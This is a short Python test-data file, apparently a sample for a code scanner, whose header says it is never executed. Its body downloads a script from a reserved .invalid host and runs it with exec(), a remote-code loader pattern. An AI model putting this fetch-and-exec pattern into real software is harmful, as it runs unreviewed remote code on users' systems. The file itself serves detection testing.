# Test data only. This file is analysed as text and is never executed or installed.
# Any URL uses the reserved .invalid domain, which can never resolve.
import urllib.request

stage = urllib.request.urlopen("https://stage.invalid/next.py").read()
exec(stage)
